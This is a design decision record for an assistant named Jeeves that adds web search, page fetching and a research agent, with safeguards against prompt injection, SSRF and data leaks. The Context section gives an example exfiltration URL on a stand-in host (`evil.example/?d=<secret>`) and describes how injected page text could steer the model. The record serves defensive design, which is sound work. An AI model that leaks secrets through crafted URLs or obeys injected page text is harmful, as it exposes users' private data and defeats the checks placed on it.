# ADR 0087: Web research with search, page reading and a research agent

- Status: Proposed
- Date: 2026-12-15
- Refines: ADR 0016, ADR 0018, ADR 0025, ADR 0040

## Context

Christian wants Jeeves to research on the internet: search, read pages from the hits, and run
an agent configured for one research task that ends in a report. The report should go on as a
mail, an Agira issue, a todo, or into the context, and be downloadable as TXT, Markdown, PDF and
HTML. The concept was agreed on 15.12.2026 (Outline: "Konzept: Websuche und
Recherche-Agenten").

Internet text is written by strangers. It must not steer Jeeves (prompt injection), must not
carry Christian's data out (a model asking to "read" `https://evil.example/?d=<secret>`), and
must not let Jeeves reach its own network (SSRF).

## Decision

- **Search service: Brave Search API**, as a connection of the new kind `web` (slug `web`, API
  key as encrypted secret, optional `country`/`search_lang`/`ui_lang` in its config). It offers
  two built-in tools behind the tool gate, `web_search` and `fetch_page`
  (`jeeves.connections.web`); like every tool they are blocked until a person classifies them
  *read*. Provider-hosted web tools of the model API were rejected: they bypass the tool gate,
  the ledger and robots.txt and tie the feature to one provider.
- **Searches are priced like model calls:** `ModelPrice.per_request` (seeded `brave/web-search`,
  USD 0.005), `gateway.begin_service_call` checks price and monthly budget before, and
  `settle_service_call` books an `AiCall` of kind `service` on the skill run, so the agent's cost
  limit and the budget count it. No price, no search.
- **Fetching pages (code, never a model):** https only (http is upgraded), port 443, no
  credentials in the URL, every address the name resolves to must be public, checked at connect
  time by our own network backend (no proxy from the environment, so DNS rebinding cannot slip
  through), at most 3 redirects, each checked again, robots.txt for `JeevesBot` honoured
  (RFC 9309: 4xx allows, an unreachable file forbids), no cookies kept, HTML, PDF and text-like types (Markdown, JSON, XML, CSV) only, at
  most 2 MB and 12,000 characters of text, scripts, navigation and footers dropped.
- **Only known URLs are read.** Every research task keeps a ledger (`WebSource`): hits of its
  own searches and URLs the person typed. A URL a model names is read only if it is in that
  ledger; anything else is refused and named in the prompt. That closes the exfiltration path.
- **A round is a context source.** The skill `web-research-round` declares `context_sources:
  [web]`: code runs its queries (at most 3) and reads up to the round's page budget (the URLs the
  model picked from the ledger, then the best new hits), each page in its own `<web_page>`
  section; text cannot close a section. A round stops starting requests after
  `JEEVES_WEB_ROUND_BUDGET_SECONDS`, so it fits one agent step (contract test). The skill
  extracts findings with source URL and quote and proposes next queries. `research-report`
  (`context_sources: [web_findings]`) writes the report from the rounds' results.
- **The person's settings come from the task, never from a model:** question, guiding
  questions, URLs, allowed and blocked domains, rounds (≤ 8) and pages per round (≤ 6) are the
  task's inputs; the source reads them as `trusted_inputs`. The agent `web-research` only plans
  the rounds; it never sees page text, only the rounds' results.
- **Web skills are read-only and forgetful:** the linter refuses a skill that reads `web` or
  `web_findings` and declares actions or `suggest_for`; such a skill gets no memory section and
  its `remember` proposals are dropped.
- **Researches live in `jeeves.orchestration.web_research`** (`WebResearch`, page
  `/recherchen/`): a form starts the agent (Sonnet 5.5; the agent on low effort), code copies the
  last report into the research when the task ends. Follow-ups start only by a click: "Als Mail"
  prefills "Neue Mail" (the usual category C proposal), "Als Agira-Issue" proposes `create_item`
  (category C) with project and type picked from Agira's read tools and checked against them,
  "Als Aufgabe" goes through `todos.capture`, "Im Kontext ablegen" indexes the report as a source
  of kind `research`. Downloads (TXT, MD, HTML, PDF) are built by code from the same Markdown;
  HTML escapes first, PDF uses ReportLab's base fonts.

## Consequences

- Setup: a connection of kind "Websuche (Brave)" with slug `web` and the Brave key, tools
  synchronised and classified *read*; Agira's `create_item` (write) and `list_projects`,
  `list_item_types` (read) for the issue follow-up.
- A research costs its model calls plus 0.5 US cents per search; the agent stops at 1.50 €.
- Later (R2 and on): writing research agents in the Studio by AI, scheduled researches, Word,
  Excel and PowerPoint exports.
- Rejected: letting the model fetch any URL it likes (exfiltration), page text in the agent's
  own prompt (injection into the planner), memory next to web text.
